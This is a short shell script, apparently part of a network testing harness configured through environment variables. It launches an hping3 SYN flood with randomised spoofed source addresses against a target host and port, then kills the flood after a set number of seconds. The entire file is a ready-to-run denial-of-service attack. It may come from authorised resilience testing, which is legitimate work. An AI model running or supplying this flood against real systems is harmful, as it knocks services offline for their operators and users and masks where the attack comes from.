#!/bin/sh

DELAY=${SYN_PACKET_DELAY_MICROSECONDS:-1000}

echo "---- [SYN FLOOD] ----"
hping3 -S -p $TARGET_PORT -i u$DELAY --rand-source $TARGET_HOST &

# Grab the process ID for the last background process (hping3)
FLOOD_PID=$!

# Wait for a specified time period then kill the hping3 process
sleep $SYN_FLOOD_TIME_SECONDS
kill $FLOOD_PID